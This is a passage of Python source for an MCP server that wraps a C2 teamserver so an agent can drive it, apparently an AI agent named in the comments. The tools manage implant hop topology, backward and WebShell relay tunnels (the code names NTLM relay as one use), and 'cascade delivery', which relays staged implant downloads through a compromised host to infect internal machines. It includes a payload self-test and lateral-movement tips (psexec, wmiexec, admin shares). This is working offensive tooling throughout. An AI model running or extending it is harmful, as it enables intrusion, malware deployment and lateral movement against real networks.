    """查询植入体多级 HOP 路由链（沿 ParentUid 推断，格式 uid@ip:uid@ip）。

    Args:
        uid: 出口植入体 UID（可传前缀，自动解析）
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    data = await _fetch_tunnel_route(api, uid)
    if not data:
        return f"查询失败或 UID 无效: {uid}"
    chain = str(data.get("routeChain") or "").strip()
    hops = int(data.get("hopCount") or 0)
    egress = str(data.get("egressUid") or uid).strip()
    lines = [f"出口 UID: {egress}", f"跳数: {hops or 1}", f"路由链: {chain or '（单跳，无 ParentUid）'}"]
    hop_list = data.get("hops") or []
    if isinstance(hop_list, list) and hop_list:
        lines.append("逐跳:")
        for i, h in enumerate(hop_list, 1):
            if isinstance(h, dict):
                lines.append(f"  {i}. {h.get('UID', '?')} @ {h.get('IP') or '—'}")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_set_topology_parent(uid: str, parent_uid: str = "") -> str:
    """设置植入体上级 ParentUid（Stowaway 式 parent/child，多跳 HOP 拓扑）。

    Args:
        uid: 当前植入体 UID（可传前缀）
        parent_uid: 上级植入体 UID；留空清除上级，改回自动推断
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    parent = parent_uid.strip()
    if parent:
        parent = await _op_uid(api, parent)
    if parent == uid:
        return "不能将自身设为上级"
    resp = await api.post("client/topology/parent", json_body={"uid": uid, "ParentUid": parent})
    if not _ok(resp):
        return f"设置失败: {_err(resp)}"
    data = resp.get("data") or {}
    chain = str(data.get("routeChain") or "").strip() if isinstance(data, dict) else ""
    parent_show = parent or "（已清除，自动推断）"
    lines = [f"已设置 {uid[:10]}… 的上级 → {parent_show}"]
    if chain:
        lines.append(f"推断路由: {chain}")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_start_backward_tunnel(
    uid: str,
    listen_addr: str,
    local_addr: str,
    mirror_port: int = 0,
    force: bool = True,
    purpose: str = "",
) -> str:
    """创建反向映射隧道（植入体监听 → TeamServer LocalAddr 桥接）。

    适用：目标只能访问植入体 IP 时的 NTLM Relay、回连等场景。

    Args:
        uid: 出口植入体 UID
        listen_addr: 植入体侧监听，如 :8080 或 0.0.0.0:445
        local_addr: TeamServer 桥接目标，如 127.0.0.1:7000
        mirror_port: TeamServer 可选镜像端口，0=不镜像
        force: 同 uid 已有隧道时先关闭
        purpose: 这条隧道的用途，会显示在控制台隧道表里；不填会由服务端补默认说明
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    if force:
        lst = await api.get("socks5/list", params={"uid": uid, "page": 1, "page_size": 50})
        if _ok(lst):
            for t in (lst.get("data") or {}).get("list") or []:
                p = str(t.get("Socks5port", ""))
                u = t.get("UserName") or ""
                pw = t.get("Password") or ""
                await api.post("socks5/close", json_body={"uid": uid, "Socks5port": p, "UserName": u, "Password": pw})
                await api.post("socks5/delete", json_body={"uid": uid, "Socks5port": p, "UserName": u, "Password": pw})
    body: dict = {
        "uid": uid,
        "Socks5port": str(mirror_port) if mirror_port > 0 else "",
        "UserName": "",
        "Password": "",
        "Type": "backward",
        "TargetAddr": listen_addr.strip(),
        "LocalAddr": local_addr.strip(),
        **_tunnel_remark(purpose),
    }
    resp = await api.post("socks5/start", json_body=body)
    if not _ok(resp):
        return f"失败: {_err(resp)}"
    route_hint = _format_route_hint(await _fetch_tunnel_route(api, uid))
    mirror = f"\n镜像: 127.0.0.1:{mirror_port}" if mirror_port > 0 else ""
    return (
        f"反向映射就绪:\n"
        f"  植入体监听: {listen_addr}\n"
        f"  TeamServer 桥接: {local_addr}{mirror}\n"
        f"{_tunnel_purpose_line(purpose)}\n"
        f"{route_hint}"
    )


# ============================================================
# 网站隧道（WebShell 侧中继）— 走宿主 REST，不经 webshell RPC
#   主机隧道 = 植入体侧 socks5/forward（easyshell_* 那套）
#   网站隧道 = 内嵌 WebShell 引擎在控制台开的中继端口，出口是 WebShell 目标
# ============================================================


def _site_tunnel_rows(data: Any) -> list[dict]:
    """`GET /tunnel/site` 的 data 可能是 list 或 {list:[...]/total}，两种都认。"""
    if isinstance(data, list):
        return [x for x in data if isinstance(x, dict)]
    if isinstance(data, dict):
        for key in ("list", "items", "rows", "tunnels"):
            rows = data.get(key)
            if isinstance(rows, list):
                return [x for x in rows if isinstance(x, dict)]
    return []


@mcp.tool()
async def site_tunnel_list(keyword: str = "", status: str = "") -> str:
    """列出「网站隧道」（WebShell 侧中继，`GET /tunnel/site`）。

    网站隧道与主机隧道的区别：主机隧道出口是植入体（socks5/forward），网站隧道出口是
    WebShell 目标，端口开在控制台本机。两者都带「用途/备注」，控制台隧道表可按用途区分。

    Args:
        keyword: 关键字过滤（目标/用途/监听地址，留空=全部）
        status: 状态过滤（如 running / stopped，留空=全部）

    Returns:
        隧道列表：id / 类型 / WebShell 目标 / 监听 / 状态 / 用途。
    """
    api = _get_api()
    params: dict[str, Any] = {}
    if keyword.strip():
        params["keyword"] = keyword.strip()
    if status.strip():
        params["status"] = status.strip()
    try:
        resp = await api.get("tunnel/site", params=params or None)
    except Exception as e:  # noqa: BLE001
        return f"查询失败 {api.base_url}: {e}"
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"

    rows = _site_tunnel_rows(resp.get("data"))
    if not rows:
        return f"没有网站隧道（keyword={keyword or '全部'}, status={status or '全部'}）"
    lines = ["网站隧道 %d 条" % len(rows), "id | 类型 | WebShell目标 | 监听 | 状态 | 用途", "-" * 96]
    for row in rows:
        tid = row.get("id") or row.get("ID") or "?"
        mode = row.get("mode") or row.get("Mode") or "?"
        shell = row.get("shellId") or row.get("ShellId") or row.get("shellID") or "?"
        host = row.get("bindHost") or row.get("BindHost") or "127.0.0.1"
        port = row.get("bindPort") or row.get("BindPort") or 0
        state = row.get("status") or row.get("Status") or "?"
        remark = str(row.get("remark") or row.get("Remark") or row.get("purpose") or "").strip() or "未填写"
        lines.append("  %-10s | %-8s | %-14s | %s:%s | %-8s | %s" % (
            str(tid)[:10], str(mode)[:8], str(shell)[:14], host, port, str(state)[:8], remark,
        ))
    return _truncate("\n".join(lines))


@mcp.tool()
async def site_tunnel_start(
    shell_id: str,
    mode: str = "socks5",
    bind_host: str = "127.0.0.1",
    bind_port: int = 0,
    target: str = "",
    purpose: str = "",
) -> str:
    """创建网站隧道（`POST /tunnel/site/start`，出口是 WebShell 目标）。

    Args:
        shell_id: WebShell 目标 id（webshell_list_targets 的「目标id」）
        mode: socks5 | http（中继协议）
        bind_host: 控制台侧监听地址，默认 127.0.0.1
        bind_port: 控制台侧监听端口，0=服务端分配
        target: 可选：仅放行/指向的内网目标 host:port（留空=按 mode 默认语义）
        purpose: **必填**——这条隧道的用途，会显示在控制台隧道表里（如「打内网 OA」）。
            为空视为参数错误，直接本地拒绝，不向后端发请求

    Returns:
        隧道 id、监听地址与用途回显。
    """
    if not (purpose or "").strip():
        raise ValueError("参数错误：purpose（隧道用途/备注）不能为空 —— 控制台隧道表要靠它区分用途")
    if not (shell_id or "").strip():
        raise ValueError("参数错误：shell_id 不能为空（先 webshell_list_targets 取目标 id）")

    body: dict[str, Any] = {
        "shellId": shell_id.strip(),
        "mode": (mode or "socks5").strip(),
        "bindHost": (bind_host or "127.0.0.1").strip(),
        "bindPort": int(bind_port or 0),
        "remark": purpose.strip(),
    }
    if (target or "").strip():
        body["target"] = target.strip()

    api = _get_api()
    try:
        resp = await api.post("tunnel/site/start", json_body=body)
    except Exception as e:  # noqa: BLE001
        return f"创建失败 {api.base_url}: {e}"
    # 服务端两种外壳都存在：{"status":200,...} 与 {"code":200,...}。只认 status 会把
    # 「该 shell 已有 running 隧道（bind_port 被自动改到 31338）」这类成功响应当成失败。
    if not (_ok(resp) or resp.get("code") == 200):
        if str(resp.get("error") or "").find("invalid_bind_port") >= 0:
            return (
                "创建失败: invalid_bind_port（bind_port 不合法）—— 建议 bind_port=0 让服务端"
                "自动分配；固定端口时要确认控制台侧该端口空闲"
            )
        return f"创建失败: {_err(resp)}"

    data = resp.get("data") if isinstance(resp.get("data"), dict) else {}
    tid = data.get("id") or data.get("ID") or "?"
    listen = data.get("listenAddr") or f"{body['bindHost']}:{data.get('bindPort') or body['bindPort']}"
    return (
        f"网站隧道已创建\n"
        f"  id: {tid}\n  模式: {body['mode']}\n  监听: {listen}\n"
        f"  目标: {body['shellId']}" + (f"\n  放行: {body['target']}" if "target" in body else "") + "\n"
        f"  用途: {purpose.strip()}\n"
        f"  停止: site_tunnel_stop('{tid}')"
    )


@mcp.tool()
async def site_tunnel_stop(tunnel_id: str) -> str:
    """停止网站隧道（`POST /tunnel/site/stop`，body `{id}`）。

    Args:
        tunnel_id: 网站隧道 id（site_tunnel_list 里的 id）

    Returns:
        停止结果（失败时带后端 error 原文，隧道可保留在表里重试）。
    """
    key = (tunnel_id or "").strip()
    if not key:
        raise ValueError("参数错误：tunnel_id 不能为空（先 site_tunnel_list 取 id）")
    api = _get_api()
    try:
        resp = await api.post("tunnel/site/stop", json_body={"id": key})
    except Exception as e:  # noqa: BLE001
        return f"停止失败 {api.base_url}: {e}"
    if not _ok(resp):
        return f"停止失败: {_err(resp)}"
    return f"已停止网站隧道 {key}（隧道记录仍在表里，可用 DELETE /tunnel/site 删除）"


# ============================================================
# WebShell 工具族（原 MoreLian 能力，内嵌引擎，走同一 host 的 RPC 端点）
#   webshell_* 精选工具 + webshell_rpc 逃生口；
#   注册在 easyshell_* 之后，命名不与既有工具冲突（skill 文档引用的 easyshell_* 不变）。
# ============================================================
# ============================================================
# 级联投递（cascade delivery）：内网横向时「马子怎么送过去」
#
# 现场问题（2026-12-13）：级联上线只有「生成带出口代理的客户端」这一条路，
# 但客户端的字节要送到子机手上 —— TeamServer 到子机网络不通，Web 投递、一键上线、
# 文件上传全都够不着。执棋于是一直在「建监听器 → 取一键命令 → 命令拉不到」里打转。
#
# 正确的物理链路只有一条：
#   子机可以访问跳板机（父机），父机可以访问 TeamServer。
#   所以让父机开一个反向隧道，把「子机的 HTTP 请求」一路中继回 TeamServer 的 C2 端口，
#   共用监听器现成的分阶段下载端点（/file/<arch>?proxy=<桥地址>）：
#
#     子机 ──HTTP──> 父机:<中继端口> ──隧道──> TeamServer:127.0.0.1:<C2端口>
#                                              └─ 分阶段端点按 ?proxy= 现场生成
#                                                 带 outboundProxy 的植入体 → 字节回流
#
#   子机跑起来后先连父机的级联桥（tcp://父机:桥端口），桥把它桥接回 C2 监听器，
#   TeamServer 按「到达的 C2 端口」反查父机、自动落 parent/child 拓扑。
#
# 这套设计的好处：
#   · 不用 Web 投递（少一个监听端口、少一道匿名下载窗口）；
#   · 不用把客户端文件传到父机磁盘（父机只做 TCP 中继，不落文件）；
#   · 一键命令的脚本/二进制仍在监听器端点上，路径、UA、PE 资源与服务端完全一致；
#   · 多级级联逐级重复同一段逻辑（每级只是换「父机」和「桥」）。
#
# 什么时候不走这里（easyshell_cascade_plan 会给出判定）：
#   · 子机能直连 TeamServer → 用 easyshell_oneclick_command，别级联；
#   · 桥端口建不起来 → 换端口 / 指定 relay_ip（多网卡）；
#   · 监听器是 kcp/dns/oss → 没有 HTTP 分阶段端点，改用 websocket/tcp 监听器。
# ============================================================

_CASCADE_LISTENER_TYPES = ("websocket", "tcp")

# 分阶段端点 arch 段（与服务端 stageArchToOSArch 一一对应）。
_CASCADE_STAGE_ARCH = {
    ("windows", "amd64"): "w64",
    ("windows", "x64"): "w64",
    ("windows", "386"): "w32",
    ("windows", "x86"): "w32",
    ("linux", "amd64"): "l64",
    ("linux", "x64"): "l64",
    ("linux", "386"): "l32",
    ("linux", "x86"): "l32",
    ("linux", "arm"): "a32",
    ("linux", "arm64"): "a64",
    ("linux", "loong64"): "l128",
    ("linux", "loongarch64"): "l128",
    ("darwin", "amd64"): "darwin_amd64",
    ("darwin", "arm64"): "darwin_arm64",
}

_CASCADE_DELIVER_PORTS = (18080, 18081, 18082, 28080, 38080)


def _stage_arch_segment(os_name: str, arch: str) -> str:
    key = (str(os_name or "").strip().lower(), str(arch or "").strip().lower())
    if key[0] in ("win", "win32", "windows"):
        key = ("windows", key[1])
    seg = _CASCADE_STAGE_ARCH.get(key)
    if seg:
        return seg
    raise ValueError(
        f"不支持的 os/arch 组合: {os_name}/{arch}；"
        "可用: windows/amd64|386, linux/amd64|386|arm64|arm|loong64, darwin/amd64|arm64"
    )


def _listener_port_of(row: dict) -> str:
    """监听地址取端口：0.0.0.0:8080 / [::]:8080 / 8080 三种写法。"""
    addr = str(row.get("ListenAddress", "")).strip()
    if not addr:
        addr = str(row.get("ConnectAddress", "")).strip()
    addr = re.sub(r"^[a-zA-Z]+://", "", addr)
    if addr.startswith("["):
        end = addr.find("]")
        if end > 0 and addr[end + 1:].startswith(":"):
            return addr[end + 2:]
        return ""
    if addr.count(":") == 1:
        return addr.split(":", 1)[1]
    return addr if addr.isdigit() else ""


async def _fetch_listeners(api) -> list[dict]:
    resp = await api.get("listener/list", params={"page": 1, "page_size": 500})
    if not _ok(resp):
        return []
    data = resp.get("data") or {}
    items = data if isinstance(data, list) else (data.get("list") or [])
    return [it for it in items if isinstance(it, dict)]


def _pick_cascade_listener(rows: list[dict], want: str) -> tuple[Optional[dict], str]:
    """挑一条「有 HTTP 分阶段端点 + 运行中」的监听器（websocket/tcp）。

    规则（与 server side relayEnsureListener 一致）：
      · 指定了 listen_address → 必须精确命中，且类型/状态合法；
      · 没指定 → 优先运行中的 websocket/tcp，其次停止态（提示先 open）；
      · kcp/dns/oss 一律拒绝（没有 curl/certutil 能拉的 HTTP 端点）。
    """
    want = str(want or "").strip()
    usable: list[dict] = []
    stopped: list[dict] = []
    unsupported: list[str] = []
    for it in rows:
        ltype = str(it.get("Type", "")).strip().lower()
        if want and str(it.get("ListenAddress", "")).strip() != want:
            continue
        if ltype not in _CASCADE_LISTENER_TYPES:
            if want:
                unsupported.append(ltype or "?")
            continue
        (usable if it.get("Status") == 1 else stopped).append(it)
    if want:
        if usable:
            return usable[0], ""
        if stopped:
            return stopped[0], "监听器处于停止状态，已按停止态继续（需要先 open 才能拉脚本）"
        if unsupported:
            return None, (
                f"监听器 {want} 是 {unsupported[0]}：没有 HTTP 分阶段端点，级联投递只能走 "
                "websocket / tcp 监听器"
            )
        return None, f"没有监听地址为 {want} 的监听器（先 easyshell_list_listeners 看一眼）"
    if usable:
        return usable[0], ""
    if stopped:
        return stopped[0], "所有 ws/tcp 监听器都处于停止状态，先 easyshell_listener_control('open', …)"
    return None, "没有 websocket/tcp 监听器；级联投递需要一条（easyshell_add_listener）"


def _is_private_ipv4(host: str) -> bool:
    parts = str(host or "").strip().split(".")
    if len(parts) != 4:
        return False
    try:
        a, b = int(parts[0]), int(parts[1])
    except ValueError:
        return False
    return a == 10 or (a == 172 and 16 <= b <= 31) or (a == 192 and b == 168)


def _same_subnet24(a: str, b: str) -> bool:
    pa, pb = str(a or "").strip().split("."), str(b or "").strip().split(".")
    if len(pa) != 4 or len(pb) != 4:
        return False
    return pa[0] == pb[0] and pa[1] == pb[1] and pa[2] == pb[2]


def _pick_relay_ip(parent: dict, child_host: str) -> tuple[str, str]:
    """父机的中继网卡：优先与子机同 /24，其次手动级联 IP > 内网 IP > 外网 IP。"""
    relay_manual = str(parent.get("RelayIP", "") or "").strip()
    internal = str(parent.get("InternalIP", "") or "").strip()
    external = str(parent.get("ExternalIP", "") or "").strip()
    child = str(child_host or "").strip()
    if child:
        for ip in (relay_manual, internal, external):
            if ip and ip != "?" and _same_subnet24(ip, child):
                return ip, f"中继网卡 {ip}（与子机 {child} 同 /24）"
    for ip, src in ((relay_manual, "手动级联IP"), (internal, "内网IP"), (external, "外网IP")):
        if ip and ip != "?":
            return ip, f"中继网卡 {ip}（{src}；子机网段与父机不同段，必要时手动指定 relay_ip）"
    return "", "父机没有可用 IP（RelayIP/内网IP/外网IP 全空）"


async def _stage_window(api, listen_address: str, seconds: int) -> str:
    """开分阶段端点窗口（永久开关已开时直接返回说明）。"""
    settings = await _settings_map(api)
    if _bool_setting(settings, "one_click_stage_enabled"):
        return "分阶段端点: 系统设置已永久开启（无窗口限制）"
    sec = _clamp_unlock_seconds(seconds)
    resp = await api.post(
        "listener/stage-temp-unlock", json_body={"listenAddress": listen_address, "durationSeconds": sec}
    )
    if not _ok(resp):
        return f"分阶段端点: 开窗失败 → {_err(resp)}（子机拉载荷会 404）"
    d = resp.get("data") or {}
    return (
        f"分阶段端点: 已临时开放 {d.get('seconds', sec)} 秒（至 {_fmt_until(d.get('until') or 0)}）"
    )


def _listener_local_host(row: dict, api) -> str:
    """C2 监听器在 TeamServer 侧的可直连地址（隧道/自检的 LocalAddr 用它）。

    监听地址可能是 0.0.0.0 / ::（通配）、也可能是某块具体网卡；只有通配时才回落到
    TeamServer 主机名 —— 写死 127.0.0.1 在「只绑了内网网卡」的部署上会拨不通。
    """
    addr = str(row.get("ListenAddress", "")).strip()
    addr = re.sub(r"^[a-zA-Z]+://", "", addr)
    host = ""
    if addr.startswith("["):
        end = addr.find("]")
        host = addr[1:end] if end > 0 else ""
    elif addr.count(":") == 1:
        host = addr.split(":", 1)[0]
    if host and host not in ("0.0.0.0", "::", "*"):
        return host
    try:
        h = (httpx.URL(api.base_url).host or "").strip()
        if h:
            return h
    except Exception:
        pass
    return "127.0.0.1"


async def _stage_selftest(api, c2_port: str, stage_path: str, arch_seg: str, proxy: str) -> tuple[bool, str]:
    """本机自检分阶段端点：确认「带 ?proxy= 的载荷」真的能拉到。

    MCP 与 TeamServer 同机（默认部署）时这一步是白送的：能在下发给子机之前，
    就把「窗口没开 / 路径写错 / 监听器类型不支持代理」全部挡掉，而不是等子机静默失败。
    """
    host = _listener_local_host({"ListenAddress": f"0.0.0.0:{c2_port}"}, api)
    url = f"http://{host}:{c2_port}{stage_path}/{arch_seg}"
    try:
        async with httpx.AsyncClient(timeout=60.0, follow_redirects=True) as c:
            r = await c.get(url, params={"proxy": proxy} if proxy else None)
    except Exception as e:  # noqa: BLE001
        return False, f"本机自检失败（{url}）：{e}；若 MCP 不在 TeamServer 本机可忽略这条"
    body = r.content or b""
    if r.status_code != 200:
        snip = body[:160].decode("utf-8", "replace").strip()
        return False, f"分阶段端点返回 {r.status_code}：{snip or '（空响应）'}（url={url}）"
    if len(body) < 100_000:
        return False, f"分阶段端点只回了 {len(body)} bytes，明显不是植入体（url={url}）"
    head = body[:4]
    if head[:2] != b"MZ" and head[:4] != b"\x7fELF" and body[0:4] != b"\xcf\xfa\xed\xfe":
        return False, f"分阶段端点回的不是 PE/ELF（头部 {head!r}，url={url}）"
    return True, f"C2 端点自检通过：{len(body)} bytes（{url}；不代表父机级联网段可达）"


async def _ensure_backward_relay(
    api, uid: str, relay_ip: str, deliver_port: int, c2_port: str, c2_host: str, purpose: str
) -> tuple[bool, str, int]:
    """在父机上建/复用「反向隧道」：父机 <relay_ip>:<deliver_port> → TeamServer <c2_host>:<c2_port>。

    为什么用 backward 而不是 forward：方向必须由子机发起（它只能到父机），
    TeamServer 不能主动去连子机网段。
    """
    relay_ip = str(relay_ip or "").strip()
    if not relay_ip:
        return False, "投递中继必须绑定指定网卡 IP（例 192.168.32.52）", deliver_port
    target = f"{relay_ip}:{deliver_port}"
    local = f"{c2_host}:{c2_port}"

    # 复用：同 uid 下已有 running + 同 target 的 backward 隧道就直接用（避免每次都新开 LISTEN）。
    lst = await api.get("socks5/list", params={"uid": uid, "page": 1, "page_size": 100})
    if _ok(lst):
        rows = (lst.get("data") or {}).get("list") or []
        for t in rows:
            if str(t.get("Type", "")).strip().lower() != "backward":
                continue
            if str(t.get("TargetAddr", "")).strip() != target:
                continue
            if int(t.get("Status") or 0) != 1:
                continue
            return True, f"反向中继复用: {target} → {str(t.get('LocalAddr') or local)}", deliver_port

    body = {
        "uid": uid,
        "Socks5port": "",
        "UserName": "",
        "Password": "",
        "Type": "backward",
        "TargetAddr": target,
        "LocalAddr": local,
        **_tunnel_remark(purpose),
    }
    resp = await api.post("socks5/start", json_body=body)
    if not _ok(resp):
        return False, f"建反向中继失败（{target} → {local}）：{_err(resp)}", deliver_port
    return True, f"反向中继就绪: {target} → {local}", deliver_port


async def _wait_cascade_child(api, parent_uid: str, known_uids: set[str], wait_seconds: int) -> str:
    """投递后等子机自己上线（按 ParentUid 认领新会话）。"""
    deadline = time.time() + max(0, min(int(wait_seconds or 0), 300))
    while time.time() < deadline:
        await asyncio.sleep(2.0)
        items = await _fetch_clients(api)
        for c in items:
            uid = str(c.get("Uid", "")).strip()
            if uid in known_uids:
                continue
            if not _online_flag(c.get("Online", "")):
                continue
            puid = str(c.get("ParentUid", "") or "").strip()
            if puid != parent_uid:
                continue  # 只认明确挂到本父机下的新会话
            return (
                f"子机已上线: {str(c.get('Computer','?'))} uid={uid[:12]} "
                f"内网 {c.get('InternalIP','?')} parent={puid[:12] or '（未标注）'}"
            )
    return ""


@mcp.tool()
async def easyshell_cascade_plan(
    parent_uid: str = "",
    child_host: str = "",
    os_name: str = "windows",
    c2_listener: str = "",
    bridge_port: int = 10800,
) -> str:
    """级联上线「先决策、后动手」：只读预检，给出唯一正确路径（不建监听器、不建桥）。

    执棋最容易钻的牛角尖（本工具就是为了掐掉它们）：
      ❌ 建一条 connect=桥地址 的「承接监听器」，再对它取一键上线命令 ——
         那个监听器的分阶段端点在它自己的 listen 端口上，桥指过去的是**别的**监听器端口，
         目标拉到的脚本/PE 与监听器配置对不上，表现为「命令拿到手、子机永远不上线」；
      ❌ 直接把跳板机 IP 填进 ListenAddress —— 平台侧绑定地址只能填本机网卡；
      ❌ 子机到不了 TeamServer 时还用 easyshell_oneclick_command / Web 投递 ——
         那条命令里的 URL 是监听器 ConnectAddress（TeamServer），子机根本拉不到。

    正确形状（本工具会逐条给出来）：
      父机建级联桥 → 父机开反向隧道把 C2 端口中继到父机网段 →
      子机从父机拉 /file/<arch>?proxy=<桥地址> → 载荷自带 outboundProxy 上线。

    Args:
        parent_uid: 跳板机（已控入口机）UID；留空则按 child_host 网段自动挑
        child_host: 子机 IP（用于挑父机、挑中继网卡、判断要不要级联）
        os_name: windows | linux | darwin
        c2_listener: 指定 C2 监听器的 ListenAddress（如 0.0.0.0:8080）；留空自动挑
        bridge_port: 桥端口（父机侧监听），默认 10800
    """
    api = _get_api()
    lines: list[str] = ["级联上线预检（只读，不动任何配置）", "=" * 46]

    clients = await _fetch_clients(api)
    online = [c for c in clients if _online_flag(c.get("Online", ""))]
    if not online:
        return "\n".join(lines + ["结论: 没有在线会话，先拿到第一台再说 —— 不要建桥/建监听器。"])

    parent: Optional[dict] = None
    if parent_uid.strip():
        try:
            resolved = await _resolve_uid(api, parent_uid.strip())
        except ValueError as e:
            return "\n".join(lines + [f"结论: {e}"])
        for c in clients:
            if str(c.get("Uid", "")).strip() == resolved:
                parent = c
                break
        if parent is None:
            return "\n".join(lines + [f"结论: UID {parent_uid} 不在客户端列表里（离线会话不能当跳板）"])
        if not _online_flag(parent.get("Online", "")):
            return "\n".join(lines + [f"结论: 父机 {parent_uid[:12]} 离线，换一台在线会话"])
    else:
        child = child_host.strip()
        if child:
            for c in online:
                if _same_subnet24(str(c.get("InternalIP", "")), child):
                    parent = c
                    break
        if parent is None:
            parent = online[0]

    p_uid = str(parent.get("Uid", "")).strip()
    relay_ip, relay_note = _pick_relay_ip(parent, child_host)
    lines.append(f"父机: {str(parent.get('Computer','?'))} uid={p_uid[:12]} 内网 {parent.get('InternalIP','?')} 外网 {parent.get('ExternalIP','?')}")
    lines.append(f"父机网卡: {relay_note}")

    direct_ok = False
    if child_host.strip():
        child_ip = child_host.strip()
        direct_ok = not _is_private_ipv4(child_ip)
    lines.append(
        "子机可达性: " + (
            "看起来是公网地址，可能能直连 TeamServer（仍建议先取一键命令试一次）"
            if direct_ok else
            "私网地址 → 走级联；子机到不了 TeamServer 的公网地址"
        )
    )

    listeners = await _fetch_listeners(api)
    chosen, note = _pick_cascade_listener(listeners, c2_listener)
    if chosen is None:
        lines += [f"监听器: {note}", "结论: 先建一条 websocket/tcp 监听器（connect 填 TeamServer 自己的地址），再回来预检。"]
        return "\n".join(lines)
    l_type = str(chosen.get("Type", "")).strip().lower()
    l_listen = str(chosen.get("ListenAddress", "")).strip()
    l_connect = str(chosen.get("ConnectAddress", "")).strip()
    c2_port = _listener_port_of(chosen)
    lines.append(f"C2 监听器: {l_type} listen={l_listen} connect={l_connect}" + (f"（{note}）" if note else ""))

    bridge_addr = ""
    resp = await api.post("client/relay-address", json_body={
        "uid": p_uid,
        "listener": l_type,
        "port": str(int(bridge_port or 10800)),
        "preview": True,
        "forceNew": False,
        **({"ip": relay_ip} if relay_ip else {}),
    })
    if _ok(resp):
        d = resp.get("data") or {}
        bridge_addr = str(d.get("address") or "")
        lines.append(f"级联桥（预览）: {bridge_addr or '（服务端未给地址）'} → 复用={d.get('reuse')} 端口={d.get('port')}")
    else:
        lines.append(f"级联桥（预览）失败: {_err(resp)}")

    arch_seg = ""
    try:
        arch_seg = _stage_arch_segment(os_name, "amd64")
    except ValueError as e:
        lines.append(f"架构: {e}")

    lines += [
        "",
        "下一步（按顺序，别换路）:",
        f"  1) easyshell_cascade_deliver(parent_uid='{p_uid[:12]}…', c2_listener='{l_listen}', "
        f"relay_ip='{relay_ip}', os_name='{os_name}') —— 一条命令完成：建桥 + 开窗 + 反向中继 + 给出投递命令",
        "  2) 把返回的投递命令丢到子机的任意命令通道（webshell / RCE / cmd exec）执行",
        "  3) easyshell_list_clients 复核：出现新会话且 ParentUid=父机 → 级联成功",
        "",
        "不要做（都是现场踩过的坑）:",
        "  - 不要用 easyshell_add_listener 建 connect=桥地址 的「承接监听器」",
        "  - 子机到不了 TeamServer 时不要用 easyshell_oneclick_command / Web 投递",
        "  - 不要把跳板机 IP 写进 ListenAddress（那是平台侧绑定地址）",
        "  - relay_ip 必须明确指定为子机所在网段上父机的网卡 IP（例 192.168.32.52），不能留空/0.0.0.0",
        f"  - 桥端口被占就换端口或让它自动顺延（当前预览: {bridge_addr or '—'}）",
    ]
    if arch_seg:
        lines.append(f"  - 子机分阶段端点会用到 arch 段: {arch_seg}（本工具自动处理）")
    return "\n".join(lines)


async def _cascade_deliver_via_api(
    api,
    uid: str,
    *,
    c2_listener: str,
    os_name: str,
    arch: str,
    child_host: str,
    relay_ip: str,
    bridge_port: int,
    deliver_port: int,
    deliver_host: str,
    duration_seconds: int,
    force_new_bridge: bool,
) -> str:
    """优先走服务端编排 `POST client/cascade/deliver`（控制台「精简级联上线」同一段逻辑）。

    返回格式化后的文案；返回空串表示「服务端没有这个接口」→ 调用方回退到本地编排。
    其它失败（父机离线/桥建不起来/中继建不起来）直接把原因带回去：服务端算得比本地准。
    """
    body = {
        "uid": uid,
        "os": os_name,
        "arch": arch,
        "listenAddress": str(c2_listener or "").strip(),
        "relayIp": str(relay_ip or "").strip(),
        "childHost": str(child_host or "").strip(),
        "bridgePort": str(bridge_port or ""),
        "deliverPort": str(deliver_port or ""),
        "deliverHost": str(deliver_host or "").strip(),
        "durationSeconds": int(duration_seconds or 0),
        "forceNew": bool(force_new_bridge),
    }
    try:
        resp = await api.post("client/cascade/deliver", json_body=body, timeout=180)
    except Exception as e:  # noqa: BLE001
        logger.info("cascade deliver api unavailable, fallback to local orchestration: %s", e)
        return ""
    if not _ok(resp):
        msg = str(_err(resp) or "")
        low = msg.lower()
        # 老服务端没有该路由 → 回退；其余按真实失败返回。
        if "404" in str(resp.get("status")) or "not found" in low or "unexpected" in low:
            return ""
        return f"级联投递失败: {msg}"
    data = resp.get("data") or {}
    if not isinstance(data, dict) or not data.get("bridge"):
        return ""
    return _fmt_cascade_deliver(data, os_name)


def _fmt_cascade_deliver(d: dict, os_name: str) -> str:
    """把 `client/cascade/deliver` 的返回排版成操作员/执行体看得懂的文案。"""
    lis = d.get("listener") or {}
    bridge = d.get("bridge") or {}
    relay = d.get("relay") or {}
    stage = d.get("stage") or {}
    test = d.get("selfTest") or {}
    cmds = d.get("commands") or {}

    lines = [f"C2 监听器: {lis.get('type')} {lis.get('listen')}（connect={lis.get('connect', '?')}）"]
    lines.append(
        f"级联桥{'复用' if bridge.get('reuse') else '新建'}: {bridge.get('address')}（父机侧 LISTEN）"
    )
    if stage.get("permanent"):
        lines.append("分阶段端点: 系统设置已永久开启（无窗口限制）")
    else:
        lines.append(
            f"分阶段端点: 已临时开放（至 {_fmt_until(stage.get('windowUntil') or 0)}，过期重新调用本工具）"
        )
    if test.get("skipped"):
        lines.append("自检: 跳过（selfTest=false）")
    elif test.get("ok"):
        lines.append("自检: " + str(test.get("message") or "通过"))
    else:
        lines.append("自检未通过: " + str(test.get("message") or ""))
    lines.append(
        f"反向中继{'复用' if relay.get('reuse') else '就绪'}: {relay.get('listen')} → {relay.get('local')}"
    )

    lines += [
        "",
        f"投递 URL（子机视角，父机 {relay.get('deliverHost')}）:",
        f"  {stage.get('url')}",
    ]
    osn = str(os_name or "windows").strip().lower()
    if osn in ("win", "win32"):
        osn = "windows"
    if osn == "linux":
        primary, backup = cmds.get("linux", ""), cmds.get("linuxWget", "")
    elif osn == "darwin":
        primary, backup = cmds.get("darwin", ""), cmds.get("generic", "")
    else:
        primary, backup = cmds.get("windows", ""), cmds.get("windowsPs", "")
    lines += [
        "",
        f"[{osn}] 在子机的命令通道里执行（webshell / RCE / cmd exec 均可）:",
        f"  {primary}",
    ]
    if backup:
        lines += ["备用（没有 certutil / curl 时）:", f"  {backup}"]
    lines += [
        "",
        "执行后：子机会先连父机 " + str(bridge.get("address") or "")
        + "（桥），桥回连 C2；随后 easyshell_list_clients 应出现 ParentUid=父机 的新会话。",
        "不通时的备选：管理共享（父机 copy \\\\子机\\C$\\… + wmic）、"
        "easyshell_start_socks5(父机) 后用本机 psexec/wmiexec 经隧道打。",
    ]
    return "\n".join(lines)


@mcp.tool()
